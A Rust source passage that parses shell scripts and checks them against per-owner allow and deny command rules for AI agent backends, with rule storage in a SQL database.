use anyhow::Result;
use chrono::{DateTime, Utc};
use serde::{Deserialize, Serialize};
use sqlx::FromRow;
use uuid::Uuid;

use crate::world::WorldStore;

pub const ENV: &str = "LOKA_COMMAND_RULES";

pub fn enforced_for(backend: &str) -> bool {
    matches!(backend, "claude" | "opencode")
}
pub const MAX_RULES_PER_OWNER: i64 = 200;
const MAX_WORDS: usize = 8;
const MAX_DEPTH: usize = 8;
const MAX_SCRIPT: usize = 256 * 1024;
const MAX_RM_GUARD_DIR: usize = 4096;
const RM_GUARD_PREFIX: &str = r"{ { \builtin test -x ";

const ALWAYS_ALLOWED: &[&str] = &[
    "cd", "pwd", "true", "false", "echo", "printf", "test", "[", "[[", "]]", "export", "unset", "set", "shopt", "setopt", "unsetopt",
    "read", "local", "declare", "typeset", "return", "exit", "break", "continue", "shift", "wait", "unalias", "type", "hash", "umask",
    ":", "{", "}", "!", "fi", "done", "esac", "then", "else", "do", "in",
];
const KEYWORDS: &[&str] = &["if", "then", "else", "elif", "do", "while", "until", "!", "{", "time"];
const HEADERS: &[&str] = &["for", "case", "select", "function"];
const TRANSPARENT: &[&str] = &["command", "builtin", "exec", "nohup", "time", "nice", "env", "timeout", "stdbuf", "xargs", "caffeinate", "noglob", "nocorrect"];
const SHELLS: &[&str] = &["bash", "sh", "zsh", "dash", "ksh"];

#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Policy {
    #[serde(default)]
    pub allow: Vec<Vec<String>>,
    #[serde(default)]
    pub deny: Vec<Vec<String>>,
}

impl Policy {
    pub fn is_empty(&self) -> bool {
        self.allow.is_empty() && self.deny.is_empty()
    }
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Blocked {
    pub command: String,
    pub reason: &'static str,
}

impl std::fmt::Display for Blocked {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        write!(f, "`{}` {}", self.command, self.reason)
    }
}

pub fn parse_rule(text: &str) -> std::result::Result<Vec<String>, &'static str> {
    let text = text.trim();
    if text.is_empty() || text.len() > 200 {
        return Err("a rule is 1 to 200 characters");
    }
    if text.chars().any(|c| matches!(c, ';' | '&' | '|' | '<' | '>' | '`' | '$' | '(' | ')' | '\n' | '\r' | '\\')) {
        return Err("a rule is a command and its first words, without shell symbols");
    }
    let mut words: Vec<String> = Vec::new();
    let mut current = String::new();
    let mut quote: Option<char> = None;
    for c in text.chars() {
        match (quote, c) {
            (Some(q), c) if c == q => quote = None,
            (Some(_), c) => current.push(c),
            (None, '\'' | '"') => quote = Some(c),
            (None, c) if c.is_whitespace() => {
                if !current.is_empty() {
                    words.push(std::mem::take(&mut current));
                }
            }
            (None, c) => current.push(c),
        }
    }
    if quote.is_some() {
        return Err("a rule has an unclosed quote");
    }
    if !current.is_empty() {
        words.push(current);
    }
    while words.last().is_some_and(|word| word == "*") {
        words.pop();
    }
    if words.is_empty() || words.len() > MAX_WORDS {
        return Err("a rule is 1 to 8 words");
    }
    if words[0].contains('*') {
        return Err("a rule must start with the command's name");
    }
    Ok(words)
}

#[derive(Clone, Debug, Default)]
struct Word {
    text: String,
    dynamic: bool,
}

type Command = Vec<Word>;

struct Lexer<'a> {
    chars: Vec<char>,
    at: usize,
    depth: usize,
    found: &'a mut Vec<Command>,
}

fn basename(word: &str) -> &str {
    word.rsplit('/').next().unwrap_or(word)
}

impl Lexer<'_> {
    fn peek(&self, offset: usize) -> Option<char> {
        self.chars.get(self.at + offset).copied()
    }

    fn nested(&mut self, script: &str) -> std::result::Result<(), &'static str> {
        if self.depth >= MAX_DEPTH {
            return Err("nests commands too deeply to check");
        }
        let commands = extract(script, self.depth + 1, &[])?;
        self.found.extend(commands);
        Ok(())
    }

    fn balanced(&mut self, open: char, close: char) -> std::result::Result<String, &'static str> {
        let mut depth = 1;
        let mut out = String::new();
        let mut quote: Option<char> = None;
        while let Some(c) = self.peek(0) {
            self.at += 1;
            match quote {
                Some('\'') if c == '\'' => quote = None,
                Some('"') if c == '"' => quote = None,
                Some('"') if c == '\\' => {
                    out.push(c);
                    if let Some(next) = self.peek(0) {
                        out.push(next);
                        self.at += 1;
                    }
                    continue;
                }
                Some(_) => {}
                None if c == '\'' || c == '"' => quote = Some(c),
                None if c == '\\' => {
                    out.push(c);
                    if let Some(next) = self.peek(0) {
                        out.push(next);
                        self.at += 1;
                    }
                    continue;
                }
                None if c == open => depth += 1,
                None if c == close => {
                    depth -= 1;
                    if depth == 0 {
                        return Ok(out);
                    }
                }
                None => {}
            }
            out.push(c);
        }
        Err("has an unclosed bracket")
    }

    fn backquoted(&mut self) -> std::result::Result<String, &'static str> {
        let mut out = String::new();
        while let Some(c) = self.peek(0) {
            self.at += 1;
            match c {
                '`' => return Ok(out),
                '\\' => {
                    if let Some(next) = self.peek(0) {
                        out.push(next);
                        self.at += 1;
                    }
                }
                c => out.push(c),
            }
        }
        Err("has an unclosed backquote")
    }

    fn dollar(&mut self, word: &mut Word) -> std::result::Result<(), &'static str> {
        word.dynamic = true;
        match self.peek(0) {
            Some('(') if self.peek(1) == Some('(') => {
                self.at += 2;
                let inner = self.balanced('(', ')')?;
                if self.peek(0) == Some(')') {
                    self.at += 1;
                }
                if inner.contains("$(") || inner.contains('`') {
                    self.nested(&inner)?;
                }
            }
            Some('(') => {
                self.at += 1;
                let inner = self.balanced('(', ')')?;
                self.nested(&inner)?;
            }
            Some('{') => {
                self.at += 1;
                let inner = self.balanced('{', '}')?;
                if inner.contains("$(") || inner.contains('`') {
                    self.nested(&inner)?;
                }
            }
            Some('\'') => {
                self.at += 1;
                while let Some(c) = self.peek(0) {
                    self.at += 1;
                    if c == '\\' {
                        self.at += 1;
                    } else if c == '\'' {
                        break;
                    }
                }
            }
            Some(c) if c.is_ascii_alphanumeric() || c == '_' => {
                while self.peek(0).is_some_and(|c| c.is_ascii_alphanumeric() || c == '_') {
                    self.at += 1;
                }
            }
            Some('@' | '*' | '#' | '?' | '-' | '$' | '!') => self.at += 1,
            _ => {
                word.text.push('$');
                word.dynamic = false;
            }
        }
        Ok(())
    }
}

fn valid_rm_guard_parent(parent: &str) -> bool {
    parent.starts_with('/')
        && parent.len() > 1
        && !parent.ends_with('/')
        && !parent.contains("//")
        && parent.chars().all(|c| c.is_ascii_alphanumeric() || "/._-".contains(c))
        && !parent.split('/').any(|part| matches!(part, "." | ".."))
}

fn rm_guard_parents_from(home: Option<&str>, config_dir: Option<&str>) -> Vec<String> {
    let mut parents = Vec::new();
    let mut push = |base: &str, suffix: &str| {
        let trimmed = base.trim_end_matches('/');
        if trimmed.is_empty() {
            return;
        }
        let candidate = format!("{trimmed}{suffix}");
        if !valid_rm_guard_parent(&candidate) {
            return;
        }
        if !parents.iter().any(|p| p == &candidate) {
            parents.push(candidate);
        }
        if let Ok(canon) = std::fs::canonicalize(trimmed) {
            if let Some(canon) = canon.to_str() {
                let canon = canon.trim_end_matches('/');
                if !canon.is_empty() {
                    let candidate = format!("{canon}{suffix}");
                    if valid_rm_guard_parent(&candidate) && !parents.iter().any(|p| p == &candidate) {
                        parents.push(candidate);
                    }
                }
            }
        }
    };
    if let Some(home) = home {
        push(home, "/.claude/rm-guard");
    }
    if let Some(config) = config_dir {
        push(config, "/rm-guard");
    }
    parents
}

fn trusted_rm_guard_parents() -> Vec<String> {
    let home = std::env::var_os("HOME").and_then(|v| v.into_string().ok());
    let config = std::env::var_os("CLAUDE_CONFIG_DIR").and_then(|v| v.into_string().ok());
    rm_guard_parents_from(home.as_deref(), config.as_deref())
}

fn valid_rm_guard_dir_in(dir: &str, parents: &[String]) -> bool {
    if dir.len() > MAX_RM_GUARD_DIR {
        return false;
    }
    let Some((parent, id)) = dir.rsplit_once('/') else { return false };
    id.len() == 32
        && id.bytes().all(|b| matches!(b, b'0'..=b'9' | b'a'..=b'f'))
        && valid_rm_guard_parent(parent)
        && parents.iter().any(|trusted| trusted == parent)
}

fn rm_guard_step_len_in(text: &str, parents: &[String]) -> Option<usize> {
    let (dir, _) = text.strip_prefix(RM_GUARD_PREFIX)?.split_once("/rm && ")?;
    if !valid_rm_guard_dir_in(dir, parents) {
        return None;
    }
    let expected = format!(
        r#"{{ {{ \builtin test -x {dir}/rm && PATH="/bin:${{PATH-}}" {dir}/rm -f >/dev/null && \builtin test -x /bin/sh && \builtin export PATH={dir}"${{PATH:+:$PATH}}" && \builtin shopt -s checkhash; }} 2>/dev/null || :; }}"#
    );
    text.starts_with(&expected).then_some(expected.len())
}

pub fn is_rm_guard_step(text: &str) -> bool {
    let trimmed = text.trim();
    let parents = trusted_rm_guard_parents();
    rm_guard_step_len_in(trimmed, &parents) == Some(trimmed.len())
}

fn valid_rm_guard_before(chars: &[char], start: usize) -> bool {
    let mut i = start;
    while i > 0 && matches!(chars[i - 1], ' ' | '\t') {
        i -= 1;
    }
    if i == 0 {
        return true;
    }
    match chars[i - 1] {
        '\n' | ';' => true,
        '&' => i >= 2 && chars[i - 2] == '&' && (i < 3 || chars[i - 3] != '&'),
        '|' => i >= 2 && chars[i - 2] == '|' && (i < 3 || chars[i - 3] != '|'),
        _ => false,
    }
}

fn valid_rm_guard_after(chars: &[char], end: usize) -> bool {
    let mut i = end;
    while i < chars.len() && matches!(chars[i], ' ' | '\t') {
        i += 1;
    }
    match chars.get(i) {
        None | Some('\n' | ';') => true,
        Some('&') => chars.get(i + 1) == Some(&'&') && chars.get(i + 2) != Some(&'&'),
        Some('|') => chars.get(i + 1) == Some(&'|') && chars.get(i + 2) != Some(&'|'),
        _ => false,
    }
}

#[derive(Default)]
struct Pending {
    heredocs: Vec<(String, bool)>,
}

#[allow(unused_assignments)]
fn extract(script: &str, depth: usize, rm_guard_parents: &[String]) -> std::result::Result<Vec<Command>, &'static str> {
    if script.len() > MAX_SCRIPT {
        return Err("is too long to check");
    }
    let mut found: Vec<Command> = Vec::new();
    let mut commands: Vec<Command> = Vec::new();
    {
        let (offsets, chars): (Vec<usize>, Vec<char>) = script.char_indices().unzip();
        let mut lexer = Lexer { chars, at: 0, depth, found: &mut found };
        let mut command: Command = Vec::new();
        let mut blocks: Vec<&'static str> = Vec::new();
        let mut word = Word::default();
        let mut in_word = false;
        let mut word_quoted = false;
        let mut skip_next = false;
        let mut heredoc_next = false;
        let mut pending = Pending::default();
        macro_rules! end_word {
            () => {{
                if in_word {
                    let done = std::mem::take(&mut word);
                    let quoted = word_quoted;
                    word_quoted = false;
                    if heredoc_next {
                        pending.heredocs.push((done.text.trim_matches(|c| c == '\'' || c == '"').to_string(), false));
                        heredoc_next = false;
                    } else if skip_next {
                        skip_next = false;
                    } else {
                        if !quoted && !done.dynamic {
                            let opener = command.iter().all(|w| !w.dynamic && KEYWORDS.contains(&w.text.as_str()));
                            match done.text.as_str() {
                                "{" if opener => blocks.push("{"),
                                "if" if opener => blocks.push("if"),
                                "case" if opener => blocks.push("case"),
                                "do" if opener => blocks.push("do"),
                                "}" if command.is_empty() && blocks.last() == Some(&"{") => {
                                    blocks.pop();
                                }
                                "fi" if command.is_empty() && blocks.last() == Some(&"if") => {
                                    blocks.pop();
                                }
                                "esac" if command.is_empty() && blocks.last() == Some(&"case") => {
                                    blocks.pop();
                                }
                                "done" if command.is_empty() && blocks.last() == Some(&"do") => {
                                    blocks.pop();
                                }
                                _ => {}
                            }
                        }
                        command.push(done);
                    }
                    in_word = false;
                }
            }};
        }
        macro_rules! end_command {
            () => {{
                end_word!();
                if !command.is_empty() {
                    commands.push(std::mem::take(&mut command));
                }
            }};
        }
        while let Some(c) = lexer.peek(0) {
            lexer.at += 1;
            match c {
                ' ' | '\t' => end_word!(),
                '\n' => {
                    end_command!();
                    for (delimiter, _) in std::mem::take(&mut pending.heredocs) {
                        loop {
                            let start = lexer.at;
                            while lexer.peek(0).is_some_and(|c| c != '\n') {
                                lexer.at += 1;
                            }
                            let line: String = lexer.chars[start..lexer.at].iter().collect();
                            if lexer.peek(0).is_some() {
                                lexer.at += 1;
                            }
                            if line.trim_start_matches('\t') == delimiter || lexer.peek(0).is_none() {
                                break;
                            }
                        }
                    }
                }
                ';' | '&' | '|' => end_command!(),
                '(' => {
                    end_command!();
                    blocks.push("(");
                }
                ')' => {
                    end_command!();
                    if blocks.last() == Some(&"(") {
                        blocks.pop();
                    }
                }
                '#' if !in_word => {
                    while lexer.peek(0).is_some_and(|c| c != '\n') {
                        lexer.at += 1;
                    }
                }
                '\\' => {
                    match lexer.peek(0) {
                        Some('\n') => lexer.at += 1,
                        Some(next) => {
                            word.text.push(next);
                            lexer.at += 1;
                            in_word = true;
                            word_quoted = true;
                        }
                        None => {}
                    }
                }
                '\'' => {
                    in_word = true;
                    word_quoted = true;
                    loop {
                        match lexer.peek(0) {
                            Some('\'') => {
                                lexer.at += 1;
                                break;
                            }
                            Some(c) => {
                                word.text.push(c);
                                lexer.at += 1;
                            }
                            None => return Err("has an unclosed quote"),
                        }
                    }
                }
                '"' => {
                    in_word = true;
                    word_quoted = true;
                    loop {
                        match lexer.peek(0) {
                            Some('"') => {
                                lexer.at += 1;
                                break;
                            }
                            Some('\\') => {
                                lexer.at += 1;
                                if let Some(next) = lexer.peek(0) {
                                    word.text.push(next);
                                    lexer.at += 1;
                                }
                            }
                            Some('$') => {
                                lexer.at += 1;
                                lexer.dollar(&mut word)?;
                            }
                            Some('`') => {
                                lexer.at += 1;
                                word.dynamic = true;
                                let inner = lexer.backquoted()?;
                                lexer.nested(&inner)?;
                            }
                            Some(c) => {
                                word.text.push(c);
                                lexer.at += 1;
                            }
                            None => return Err("has an unclosed quote"),
                        }
                    }
                }
                '$' => {
                    in_word = true;
                    lexer.dollar(&mut word)?;
                }
                '`' => {
                    in_word = true;
                    word.dynamic = true;
                    let inner = lexer.backquoted()?;
                    lexer.nested(&inner)?;
                }
                '<' | '>' => {
                    if lexer.peek(0) == Some('(') {
                        lexer.at += 1;
                        let inner = lexer.balanced('(', ')')?;
                        lexer.nested(&inner)?;
                        in_word = true;
                        word.dynamic = true;
                        continue;
                    }
                    if in_word && !word.dynamic && word.text.chars().all(|c| c.is_ascii_digit()) {
                        word = Word::default();
                        in_word = false;
                        word_quoted = false;
                    } else {
                        end_word!();
                    }
                    if c == '<' && lexer.peek(0) == Some('<') && lexer.peek(1) == Some('<') {
                        lexer.at += 2;
                        skip_next = true;
                    } else if c == '<' && lexer.peek(0) == Some('<') {
                        lexer.at += 1;
                        if lexer.peek(0) == Some('-') {
                            lexer.at += 1;
                        }
                        heredoc_next = true;
                    } else {
                        while matches!(lexer.peek(0), Some('>' | '<' | '|' | '&')) {
                            lexer.at += 1;
                        }
                        if lexer.peek(0).is_some_and(|c| c.is_ascii_digit()) && lexer.chars.get(lexer.at - 1) == Some(&'&') {
                            while lexer.peek(0).is_some_and(|c| c.is_ascii_digit() || c == '-') {
                                lexer.at += 1;
                            }
                        } else if lexer.chars.get(lexer.at - 1) == Some(&'&') && lexer.peek(0) == Some('-') {
                            lexer.at += 1;
                        } else {
                            skip_next = true;
                        }
                    }
                }
                '{' if !rm_guard_parents.is_empty()
                    && depth == 0
                    && blocks.is_empty()
                    && !in_word
                    && command.is_empty()
                    && !skip_next
                    && !heredoc_next
                    && pending.heredocs.is_empty() =>
                {
                    let start = lexer.at - 1;
                    if valid_rm_guard_before(&lexer.chars, start) {
                        if let Some(len) = rm_guard_step_len_in(&script[offsets[start]..], rm_guard_parents) {
                            let end = start + len;
                            if valid_rm_guard_after(&lexer.chars, end) {
                                lexer.at = end;
                                continue;
                            }
                        }
                    }
                    word.text.push(c);
                    in_word = true;
                }
                c => {
                    word.text.push(c);
                    in_word = true;
                }
            }
        }
        end_command!();
        if heredoc_next || skip_next {
            return Err("ends in the middle of a redirection");
        }
    }
    found.extend(commands);
    Ok(found)
}

fn is_assignment(word: &Word) -> bool {
    let Some((name, _)) = word.text.split_once('=') else { return false };
    !name.is_empty() && name.chars().next().is_some_and(|c| c.is_ascii_alphabetic() || c == '_') && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
}

fn glob(pattern: &str, text: &str) -> bool {
    match pattern.split_once('*') {
        None => pattern == text,
        Some((head, tail)) => {
            let Some(rest) = text.strip_prefix(head) else { return false };
            if tail.is_empty() {
                return true;
            }
            (0..=rest.len()).filter(|&i| rest.is_char_boundary(i)).any(|i| glob(tail, &rest[i..]))
        }
    }
}

fn matches(rule: &[String], words: &[Word]) -> bool {
    if words.len() < rule.len() {
        return false;
    }
    rule.iter().zip(words).enumerate().all(|(index, (pattern, word))| {
        if word.dynamic {
            return false;
        }
        let text = if index == 0 { basename(&word.text) } else { word.text.as_str() };
        let pattern = if index == 0 { basename(pattern) } else { pattern.as_str() };
        glob(pattern, text)
    })
}

fn shown(words: &[Word]) -> String {
    let text = words.iter().map(|w| if w.dynamic { "$…" } else { w.text.as_str() }).collect::<Vec<_>>().join(" ");
    let mut text: String = text.chars().take(120).collect();
    if words.iter().map(|w| w.text.len() + 1).sum::<usize>() > 120 {
        text.push('…');
    }
    text
}

fn wrapped(words: &[Word]) -> Option<(usize, Option<String>)> {
    let first = basename(&words[0].text);
    if first == "eval" {
        return None;
    }
    if SHELLS.contains(&first) {
        let at = words.iter().position(|w| !w.dynamic && w.text.starts_with('-') && !w.text.starts_with("--") && w.text.contains('c'))?;
        return words.get(at + 1).map(|script| (words.len(), (!script.dynamic).then(|| script.text.clone()).or(Some(String::new()))));
    }
    if !TRANSPARENT.contains(&first) && first != "sudo" && first != "doas" {
        return None;
    }
    let mut index = 1;
    while let Some(word) = words.get(index) {
        let text = word.text.as_str();
        let option_value = matches!((first, text), ("nice", "-n") | ("sudo", "-u" | "-g" | "-C" | "-D") | ("timeout", "-s" | "-k" | "--signal" | "--kill-after") | ("xargs", "-n" | "-L" | "-P" | "-s" | "-I" | "-E" | "-d" | "-a"));
        if text.starts_with('-') && !word.dynamic {
            index += if option_value { 2 } else { 1 };
            continue;
        }
        if first == "env" && is_assignment(word) {
            index += 1;
            continue;
        }
        if first == "timeout" && index == 1 + words[1..].iter().take_while(|w| w.text.starts_with('-')).count() {
            index += 1;
            continue;
        }
        break;
    }
    Some((index, None))
}

fn check_command(policy: &Policy, words: &[Word], depth: usize, found: &mut Vec<Vec<String>>) -> std::result::Result<(), Blocked> {
    let mut words: Vec<Word> = words.iter().skip_while(|w| is_assignment(w)).cloned().collect();
    while words.first().is_some_and(|w| !w.dynamic && KEYWORDS.contains(&w.text.as_str())) {
        words.remove(0);
    }
    let Some(first) = words.first() else { return Ok(()) };
    if !first.dynamic && HEADERS.contains(&first.text.as_str()) {
        return Ok(());
    }
    if first.dynamic {
        return Err(Blocked { command: shown(&words), reason: "runs a command whose name is only known when it runs, which command rules cannot check" });
    }
    if depth > MAX_DEPTH {
        return Err(Blocked { command: shown(&words), reason: "nests commands too deeply to check" });
    }
    if policy.deny.iter().any(|rule| matches(rule, &words)) {
        return Err(Blocked { command: shown(&words), reason: "matches a blocked command rule" });
    }
    let name = basename(&first.text);
    if name == "eval" {
        if words[1..].iter().any(|w| w.dynamic) {
            return Err(Blocked { command: shown(&words), reason: "evaluates text only known when it runs, which command rules cannot check" });
        }
        let script = words[1..].iter().map(|w| w.text.as_str()).collect::<Vec<_>>().join(" ");
        return check_script(policy, &script, depth + 1, found);
    }
    if matches!(name, "source" | ".") {
        let snapshot = words.get(1).is_some_and(|w| !w.dynamic && w.text.contains("/shell-snapshots/"));
        if snapshot || policy.allow.is_empty() {
            return Ok(());
        }
        if policy.allow.iter().any(|rule| matches(rule, &words)) {
            found.push(texts(&words));
            return Ok(());
        }
        return Err(Blocked { command: shown(&words), reason: "runs a script file that is not on the allowed command rules" });
    }
    if name == "trap" {
        if let Some(action) = words.get(1).filter(|w| !w.dynamic) {
            check_script(policy, &action.text, depth + 1, found)?;
        }
        return Ok(());
    }
    if let Some((rest, script)) = wrapped(&words) {
        let gated = matches!(name, "sudo" | "doas");
        if gated && !policy.allow.is_empty() && !policy.allow.iter().any(|rule| matches(rule, &words)) {
            return Err(Blocked { command: shown(&words), reason: "is not on the allowed command rules" });
        }
        if let Some(script) = script {
            if script.is_empty() {
                return Err(Blocked { command: shown(&words), reason: "runs shell text only known when it runs, which command rules cannot check" });
            }
            return check_script(policy, &script, depth + 1, found);
        }
        if rest < words.len() {
            return check_command(policy, &words[rest..], depth + 1, found);
        }
        return Ok(());
    }
    if policy.allow.is_empty() || ALWAYS_ALLOWED.contains(&name) {
        return Ok(());
    }
    if policy.allow.iter().any(|rule| matches(rule, &words)) {
        found.push(texts(&words));
        return Ok(());
    }
    Err(Blocked { command: shown(&words), reason: "is not on the allowed command rules" })
}

fn texts(words: &[Word]) -> Vec<String> {
    words.iter().map(|w| w.text.clone()).collect()
}

fn check_script_with_parents(policy: &Policy, script: &str, depth: usize, rm_guard_parents: &[String], found: &mut Vec<Vec<String>>) -> std::result::Result<(), Blocked> {
    let commands = extract(script, depth, rm_guard_parents).map_err(|reason| Blocked { command: script.chars().take(80).collect(), reason })?;
    for command in &commands {
        check_command(policy, command, depth, found)?;
    }
    Ok(())
}

fn check_script(policy: &Policy, script: &str, depth: usize, found: &mut Vec<Vec<String>>) -> std::result::Result<(), Blocked> {
    let parents = if depth == 0 { trusted_rm_guard_parents() } else { Vec::new() };
    check_script_with_parents(policy, script, depth, &parents, found)
}

pub fn check(policy: &Policy, script: &str) -> std::result::Result<(), Blocked> {
    if policy.is_empty() {
        return Ok(());
    }
    check_script(policy, script, 0, &mut Vec::new())
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Seen {
    pub assignments: Vec<String>,
    pub words: Vec<String>,
}

pub fn every_command(script: &str) -> std::result::Result<Vec<Seen>, &'static str> {
    let mut out = Vec::new();
    collect_script(script, 0, &mut out)?;
    Ok(out)
}

fn seen_text(word: &Word) -> String {
    if word.dynamic {
        "$…".to_string()
    } else {
        word.text.clone()
    }
}

fn collect_script(script: &str, depth: usize, out: &mut Vec<Seen>) -> std::result::Result<(), &'static str> {
    if depth > MAX_DEPTH {
        return Err("nests commands too deeply to check");
    }
    let parents = if depth == 0 { trusted_rm_guard_parents() } else { Vec::new() };
    for command in extract(script, depth, &parents)? {
        collect_command(&command, depth, out)?;
    }
    Ok(())
}

fn collect_command(words: &[Word], depth: usize, out: &mut Vec<Seen>) -> std::result::Result<(), &'static str> {
    if depth > MAX_DEPTH {
        return Err("nests commands too deeply to check");
    }
    let assignments: Vec<String> = words.iter().take_while(|w| is_assignment(w)).map(seen_text).collect();
    let mut rest: Vec<Word> = words.iter().skip_while(|w| is_assignment(w)).cloned().collect();
    while rest.first().is_some_and(|w| !w.dynamic && KEYWORDS.contains(&w.text.as_str())) {
        rest.remove(0);
    }
    out.push(Seen { assignments, words: rest.iter().map(seen_text).collect() });
    let Some(first) = rest.first() else { return Ok(()) };
    if first.dynamic {
        return Ok(());
    }
    let name = basename(&first.text);
    if name == "eval" {
        if rest[1..].iter().any(|w| w.dynamic) {
            return Err("evaluates text only known when it runs");
        }
        let script = rest[1..].iter().map(|w| w.text.as_str()).collect::<Vec<_>>().join(" ");
        return collect_script(&script, depth + 1, out);
    }
    if name == "trap" {
        if let Some(action) = rest.get(1).filter(|w| !w.dynamic) {
            collect_script(&action.text, depth + 1, out)?;
        }
        return Ok(());
    }
    if let Some((at, script)) = wrapped(&rest) {
        if name == "env" {
            let set: Vec<String> = rest[1..at.min(rest.len())].iter().filter(|w| is_assignment(w)).map(seen_text).collect();
            out.push(Seen { assignments: set, words: Vec::new() });
        }
        if let Some(script) = script {
            if script.is_empty() {
                return Err("runs shell text only known when it runs");
            }
            return collect_script(&script, depth + 1, out);
        }
        if at < rest.len() {
            return collect_command(&rest[at..], depth + 1, out);
        }
    }
    Ok(())
}

pub fn rule_matches(rule: &[String], words: &[String]) -> bool {
    let words: Vec<Word> = words.iter().map(|text| Word { text: text.clone(), ..Word::default() }).collect();
    matches(rule, &words)
}

pub fn granted_commands(grants: &[Vec<String>], script: &str) -> Option<Vec<Vec<String>>> {
    if grants.is_empty() {
        return None;
    }
    let policy = Policy { allow: grants.to_vec(), deny: Vec::new() };
    let mut found = Vec::new();
    check_script(&policy, script, 0, &mut found).ok()?;
    (!found.is_empty()).then_some(found)
}

pub fn shell_script(args: &[String]) -> Option<&str> {
    let mut index = 0;
    while let Some(arg) = args.get(index) {
        if arg.starts_with('-') && !arg.starts_with("--") && arg.contains('c') {
            let mut rest = args[index + 1..].iter().skip_while(|a| a.starts_with('-') && a.as_str() != "--");
            let script = match rest.next() {
                Some(dashes) if dashes == "--" => rest.next(),
                other => other,
            };
            return script.map(String::as_str);
        }
        if arg.starts_with('-') || arg.starts_with('+') {
            index += 1;
            continue;
        }
        return None;
    }
    None
}

pub fn granted_shell(grants: &[Vec<String>], args: &[String]) -> Option<Vec<Vec<String>>> {
    granted_commands(grants, shell_script(args)?)
}

pub fn commands(script: &str) -> std::result::Result<Vec<Vec<String>>, &'static str> {
    let mut out = Vec::new();
    for words in extract(script, 0, &[])? {
        let mut words: Vec<Word> = words.into_iter().skip_while(is_assignment).collect();
        while words.first().is_some_and(|w| !w.dynamic && KEYWORDS.contains(&w.text.as_str())) {
            words.remove(0);
        }
        let Some(first) = words.first() else { continue };
        if words.iter().any(|w| w.dynamic) {
            return Err("uses values only known when it runs, so it cannot be approved ahead of time");
        }
        let name = basename(&first.text);
        if HEADERS.contains(&first.text.as_str()) || ALWAYS_ALLOWED.contains(&name) {
            continue;
        }
        out.push(texts(&words));
    }
    if out.is_empty() {
        return Err("has no command to approve");
    }
    Ok(out)
}

pub fn check_shell_args(policy: &Policy, args: &[String]) -> std::result::Result<(), Blocked> {
    if policy.is_empty() {
        return Ok(());
    }
    let mut index = 0;
    while let Some(arg) = args.get(index) {
        if arg == "--" {
            index += 1;
            break;
        }
        if arg.starts_with('-') && !arg.starts_with("--") && arg.contains('c') {
            let mut rest = args[index + 1..].iter().skip_while(|a| a.starts_with('-') && a.as_str() != "--");
            let script = match rest.next() {
                Some(dashes) if dashes == "--" => rest.next(),
                other => other,
            };
            return match script {
                Some(script) => check(policy, script),
                None => Err(Blocked { command: args.join(" "), reason: "starts a shell without a command, which command rules cannot check" }),
            };
        }
        if arg.starts_with('-') || arg.starts_with('+') {
            index += 1;
            continue;
        }
        break;
    }
    if policy.allow.is_empty() && args.get(index).is_none() {
        return Ok(());
    }
    Err(Blocked { command: args.join(" ").chars().take(80).collect(), reason: "starts a shell without a command, which command rules cannot check" })
}

#[derive(Clone, Debug, FromRow, Serialize)]
pub struct CommandRule {
    pub id: Uuid,
    pub agent_id: Option<Uuid>,
    pub kind: String,
    pub rule: String,
    pub created_by: String,
    pub created_at: DateTime<Utc>,
}

#[derive(Debug, PartialEq, Eq)]
pub enum RuleError {
    Invalid(&'static str),
    NotYourAgent,
    TooMany,
}

impl std::fmt::Display for RuleError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            RuleError::Invalid(reason) => f.write_str(reason),
            RuleError::NotYourAgent => f.write_str("that agent is not yours"),
            RuleError::TooMany => write!(f, "you can have at most {MAX_RULES_PER_OWNER} command rules"),
        }
    }
}

pub fn has_url_scheme(text: &str) -> bool {
    let Some((scheme, rest)) = text.split_once("://") else {
        return false;
    };
    let mut scheme_chars = scheme.chars();
    let valid_scheme = scheme_chars.next().is_some_and(|c| c.is_ascii_alphabetic())
        && scheme_chars.all(|c| c.is_ascii_alphanumeric() || matches!(c, '+' | '-' | '.'));
    let valid_host = rest.chars().next().is_some_and(|c| c.is_ascii_alphanumeric() || c == '[');
    valid_scheme && valid_host
}

pub fn plain_host_word(word: &str) -> bool {
    if word.starts_with('~') || word.contains(['*', '[', '$', '`']) {
        return false;
    }
    if word.contains('?') && !has_url_scheme(word) {
        return false;
    }
    true
}

pub fn normalized(words: &[String]) -> String {
    words
        .iter()
        .map(|w| if w.chars().any(char::is_whitespace) { format!("'{w}'") } else { w.clone() })
        .collect::<Vec<_>>()
        .join(" ")
}

impl WorldStore {
    pub async fn list_command_rules(&self, owner: Uuid, org: Uuid) -> Result<Vec<CommandRule>> {
        Ok(sqlx::query_as::<_, CommandRule>(
            "SELECT id, agent_id, kind, rule, created_by, created_at FROM world_command_rules
             WHERE owner_user_id = $1 AND org_id = $2 ORDER BY agent_id NULLS FIRST, kind, rule",
        )
        .bind(owner)
        .bind(org)
        .fetch_all(self.pool())
        .await?)
    }

    pub async fn add_command_rule(
        &self,
        owner: Uuid,
        org: Uuid,
        agent_id: Option<Uuid>,
        kind: &str,
        rule: &str,
        by: &str,
    ) -> Result<std::result::Result<CommandRule, RuleError>> {
        if !matches!(kind, "allow" | "deny") {
            return Ok(Err(RuleError::Invalid("a rule is allow or deny")));
        }
        let words = match parse_rule(rule) {
            Ok(words) => words,
            Err(reason) => return Ok(Err(RuleError::Invalid(reason))),
        };
        let rule = normalized(&words);
        let mut tx = self.pool().begin().await?;
        sqlx::query("SELECT pg_advisory_xact_lock(hashtext('command_rules:' || $1::text || ':' || $2::text))")
            .bind(owner)
            .bind(org)
            .execute(&mut *tx)
            .await?;
        if let Some(agent) = agent_id {
            let mine: Option<i32> = sqlx::query_scalar("SELECT 1 FROM agent_profiles WHERE id = $1 AND owner_user_id = $2 AND org_id = $3")
                .bind(agent)
                .bind(owner)
                .bind(org)
                .fetch_optional(&mut *tx)
                .await?;
            if mine.is_none() {
                return Ok(Err(RuleError::NotYourAgent));
            }
        }
        let count: i64 = sqlx::query_scalar("SELECT COUNT(*) FROM world_command_rules WHERE owner_user_id = $1 AND org_id = $2")
            .bind(owner)
            .bind(org)
            .fetch_one(&mut *tx)
            .await?;
        if count >= MAX_RULES_PER_OWNER {
            return Ok(Err(RuleError::TooMany));
        }
        let saved = sqlx::query_as::<_, CommandRule>(
